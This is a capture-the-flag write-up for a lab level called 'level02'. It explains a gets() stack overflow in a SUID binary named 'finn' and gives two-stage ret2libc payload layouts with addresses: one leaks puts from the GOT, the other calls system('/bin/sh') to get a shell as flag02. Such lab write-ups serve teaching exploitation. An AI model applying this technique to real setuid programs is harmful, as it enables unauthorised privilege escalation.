# level02 — finn (local SUID pwn, ret2libc w/ leak)

`finn` is SUID **flag02**, NON-PIE (0x400000), NX, **No canary, No RELRO**. Source: finn.c.

## Vulnerability
`handle_transaction()` reads `char request[96]` with **`gets()`** → stack overflow.
The author even planted a gadget:
```
_finn_gadgets: pop rdi ; pop rsi ; pop rdx ; ret    @ 0x401236
```
`setreuid(geteuid(),geteuid())` → spawned shell runs as flag02.

## No free leak -> 2-stage ret2libc
Offset to RIP = `0x68 + 4*8` = **136** (prologue: push r13/r12/rbp/rbx, sub rsp,0x68;
gets buffer is at rsp).

- **Stage 1 (leak):** `puts(puts@got)` then return to the function entry (0x40123a).
  ```
  pad(136) + POP3 + puts@got(0x403508) + 0 + 0 + puts@plt(0x4010e0) + entry(0x40123a)
  ```
  `libc_base = leaked_puts - libc.sym.puts`.
- **Stage 2 (shell):** `system("/bin/sh")`.
  ```
  pad(136) + POP3 + binsh + 0 + 0 + ret + system
  ```

`exploit.py` runs both stages against a fresh process and `cat`s the flag.

## Result
```
uid=1014(flag02) ...
flag02 .pass -> level03 password  (see ./flag)
```
